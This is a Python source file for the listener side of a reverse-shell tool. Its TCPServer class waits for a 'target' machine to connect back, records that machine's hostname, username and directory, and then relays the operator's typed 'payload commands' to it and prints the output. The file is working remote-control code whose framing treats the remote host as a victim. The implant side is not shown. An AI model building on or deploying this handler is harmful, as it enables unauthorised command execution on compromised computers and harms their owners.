"Server Side Script"
from .TCPParent import *
from .Constants import *
from colorama import Fore, init
from typing import Literal
import socket
import json
import sys
import os

init(autoreset=True)

__all__ = ["TCPServer"]


class TCPServer(TCPParent):
    def __init__(self, IP: str, PORT: int | str) -> None:
        super().__init__(IP, PORT)
        self.__IP: str = IP
        self.__PORT: int = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")
        self.__currentDir = "~"
        self.__hostname = ""
        self.__username = ""

    def listen(self) -> None:
        try:
            self.__socket.bind((self.__IP, self.__PORT))
            sys.stdout.write(
                generalPrint(
                    "*",
                    "Connection Successful",
                    f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}""",
                )
            )

            self.__socket.listen(1)
            client, address = self.__socket.accept()

            response = client.recv(1024).decode()
            if response and response.strip().startswith("x-t"):
                obj = json.loads(response.removeprefix("x-t"))
                self.__currentDir = obj.get("pwd", "~")
                self.__hostname = obj.get("hostname", "hostname-null")
                self.__username = obj.get("username", "username-null")

            sys.stdout.write(
                generalPrint(
                    "+", "Connection Accepted", f"""    -> {address[0]}:{address[1]}"""
                )
            )
            self.__handleCommand(client, address)
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError",
            )
        except Exception as e:
            self.__printErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(self, client: socket.socket, address: tuple[str, int]) -> None:
        self.terminalClean("clear")
        self.styled_print(
            "Execute your Payload Commands (type 'Help' to see available commands).",
            message_type="internal",
        )
        print()
        try:
            while True:
                input_string = self.getTerminalString(
                    self.__username, self.__hostname, self.__currentDir
                )
                command = input(input_string)
                if (
                    command.lower() in SERVER_INTERNAL_COMMAND
                    or command.lower().split(" ")[0] in SERVER_INTERNAL_COMMAND
                ):
                    returns = self.__handleInternalCommand(command, address)
                    if not returns:
                        print()
                else:
                    returns = self.__handleExternalCommand(client, command)
                    if not returns:
                        print()
        except KeyboardInterrupt:
            self.close(client)
            print(self.endingStatement)
            sys.exit(0)

    def __handleInternalCommand(
        self, command: str, address: tuple[str, int]
    ) -> bool | None:
        if command.lower() == "help":
            print(f"{Fore.CYAN}Help is not implemented yet!!")  # ! For now

        elif command.lower() in ["cls", "clear", "clean"]:
            self.terminalClean(command.lower())
            return True

        elif command.lower().split(" ")[0] == "echo":
            full_content = command.removeprefix("echo").lstrip()

            if ">>" in full_content:
                content, output = full_content.split(">>")
                if output.strip() != "":
                    file = open(output, "a")
                    file.write(content.rstrip())
                    file.close()
            elif ">" in full_content:
                content, output = full_content.split(">")
                if output.strip() != "":
                    file = open(output, "w")
                    file.write(content.rstrip())
                    file.close()
            else:
                if full_content != "":
                    print(f"{full_content}")

        elif command.lower().split(" ")[0] == "target":
            cmd = command.lower().removeprefix("target").lstrip()

            if cmd == "endpoint":
                print()
                sys.stdout.write(
                    f"{Fore.CYAN}Target is Listening from \n{Fore.LIGHTCYAN_EX}    IP   -> {address[0]}\n    PORT -> {address[1]}\n"
                )

        else:
            print("Command is not available for now.")

    def __handleExternalCommand(self, client: socket.socket, command: str) -> bool | None:
        if len(command) > 0:
            self.send(client, command)
            response = self.read(client)

            if command.lower() == "exit":
                self.close(client)
                print(self.endingStatement)
                sys.exit(0)

            if response.strip() != "":
                if response.startswith(MOD_IDENTIFIER["error"]):
                    sys.stderr.write(f"{response.removeprefix(MOD_IDENTIFIER['error'])}")
                elif response.startswith(MOD_IDENTIFIER["success"]):
                    response = response.removeprefix(MOD_IDENTIFIER["success"])
                    if command.lower().startswith("cd "):
                        self.__currentDir = response
                    else:
                        sys.stdout.write(response)
            else:
                self.styled_print(
                    "Command returned None", "Execution Successful:", "okay", 1
                )
        else:
            print(f"{Fore.CYAN}Empty command doesn't make sense.")

    def close(self, client: socket.socket) -> None:
        try:
            client.close()
            self.__socket.close()
        except OSError:
            ...

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
